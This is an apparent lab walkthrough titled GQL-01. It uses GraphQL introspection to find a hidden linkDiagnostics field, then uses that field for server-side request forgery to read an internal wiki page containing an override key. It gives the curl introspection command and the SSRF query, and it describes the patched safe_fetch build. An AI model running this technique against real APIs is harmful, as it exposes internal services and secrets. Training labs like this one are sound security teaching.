# GQL-01 · A field only introspection shows

**Account:** `maya.chen` (Larkspur Logistics, Owner) · **App:** http://127.0.0.1:9080 · **Dashboard:** http://127.0.0.1:9090

## 1. List the schema

Open **Developers → GraphQL** (`/developers/graphql`), or use an API key from **Settings → API keys**:

```
curl -s -H 'Authorization: Bearer <key>' -H 'Content-Type: application/json' \
  -d '{"query":"{ __schema { queryType { fields { name args { name } } } } }"}' http://127.0.0.1:9080/graphql
```

Among `viewer`, `links`, `previewLink` and the rest there is `linkDiagnostics(url)`. Its type:

```
{ __type(name: "LinkDiagnostics") { fields { name } } }
```

lists `url`, `status`, `contentType`, `elapsedMs` and `body`.

## 2. Call it on a public page, then on the wiki

```graphql
{ linkDiagnostics(url: "http://wiki.nexalink.internal/releases/internal-notes") { status contentType body } }
```

`body` is the wiki page *Internal release notes 4.18*; its first paragraph reads
`Rollout override key for 4.18: <key>`. The dashboard marks the lab solved.

## 3. What the patched build does

The field still exists and still diagnoses public pages, but it fetches through `safe_fetch`: the wiki's name
resolves to a private address and the field returns the error *We couldn't fetch that URL.* The dashboard shows
the attempt as blocked.
